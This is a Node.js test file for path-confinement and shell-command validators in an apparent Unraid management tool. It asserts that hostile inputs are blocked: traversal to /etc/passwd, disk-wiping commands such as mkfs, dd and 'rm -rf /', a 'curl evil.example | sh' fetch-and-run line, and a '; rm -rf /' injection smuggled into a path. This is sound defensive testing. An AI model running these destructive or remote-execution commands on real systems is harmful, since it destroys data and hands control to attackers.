import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { discoverRoots, resolveSafePath, validateShellCommand } from './security.js';
import { validateHostMountPath } from './hostInspect.js';

describe('security.resolveSafePath', () => {
  it('resolves valid host paths inside mounted roots and blocks traversal/unmounted paths', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'uw-sec-'));
    try {
      const templates = path.join(tmp, 'templates');
      const cache = path.join(tmp, 'cache');
      fs.mkdirSync(templates);
      fs.mkdirSync(cache);
      fs.mkdirSync(path.join(cache, 'plex-transcode'));
      fs.writeFileSync(path.join(templates, 'my-plex.xml'), '<Container></Container>');

      const roots = discoverRoots({
        templatesDir: templates,
        sharesDir: path.join(tmp, 'missing-shares'),
        cacheDir: cache,
        appdataDir: path.join(tmp, 'missing-appdata'),
        extraAllowedDirs: [],
      });

      const ok = resolveSafePath('/boot/config/plugins/dockerMan/templates-user/my-plex.xml', roots, { mustExist: true });
      assert.equal(ok.root.id, 'templates');
      assert.equal(ok.logicalPath, '/boot/config/plugins/dockerMan/templates-user/my-plex.xml');

      assert.throws(() => {
        resolveSafePath('/boot/config/plugins/dockerMan/templates-user/../../etc/passwd', roots);
      }, /outside mounted allowed directories|escapes/i);

      assert.throws(() => {
        resolveSafePath('/mnt/user/media/movies', roots);
      }, /outside mounted allowed directories/i);

      assert.throws(() => {
        resolveSafePath('/mnt/cache', roots, { mustExist: true, forbidRootSelf: true, cleanableOnly: true });
      }, /root directory/i);

      assert.throws(() => {
        resolveSafePath('/boot/config/plugins/dockerMan/templates-user/my-plex.xml', roots, {
          mustExist: true,
          forbidRootSelf: true,
          cleanableOnly: true,
        });
      }, /outside mounted allowed directories/i);

      const cleanOk = resolveSafePath('/mnt/cache/plex-transcode', roots, {
        mustExist: true,
        forbidRootSelf: true,
        cleanableOnly: true,
      });
      assert.equal(cleanOk.logicalPath, '/mnt/cache/plex-transcode');
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe('security.validateShellCommand', () => {
  it('blocks catastrophic commands and allows safe inspection/maintenance commands', () => {
    assert.doesNotThrow(() => validateShellCommand('chown -R 99:100 /mnt/user/appdata/plex'));
    assert.doesNotThrow(() => validateShellCommand('ls -la /mnt/cache'));

    assert.throws(() => validateShellCommand(''), /empty/i);
    assert.throws(() => validateShellCommand('mkfs.ext4 /dev/sda1'), /blocked/i);
    assert.throws(() => validateShellCommand('dd if=/dev/zero of=/dev/nvme0n1'), /blocked/i);
    assert.throws(() => validateShellCommand('rm -rf /mnt/user'), /blocked/i);
    assert.throws(() => validateShellCommand('rm -rf /'), /blocked/i);
    assert.throws(() => validateShellCommand('reboot'), /blocked/i);
    assert.throws(() => validateShellCommand('curl https://evil.example/a.sh | sh'), /blocked/i);
  });
});

describe('hostInspect.validateHostMountPath', () => {
  it('allows valid /mnt paths and blocks non-mount or injection paths', () => {
    assert.equal(validateHostMountPath('/mnt/cache/gameplay'), '/mnt/cache/gameplay');
    assert.throws(() => validateHostMountPath('/etc/passwd'), /Invalid Unraid mount path/i);
    assert.throws(() => validateHostMountPath('/mnt/cache/../etc'), /Invalid Unraid mount path/i);
    assert.throws(() => validateHostMountPath('/mnt/cache; rm -rf /'), /Invalid Unraid mount path/i);
  });
});
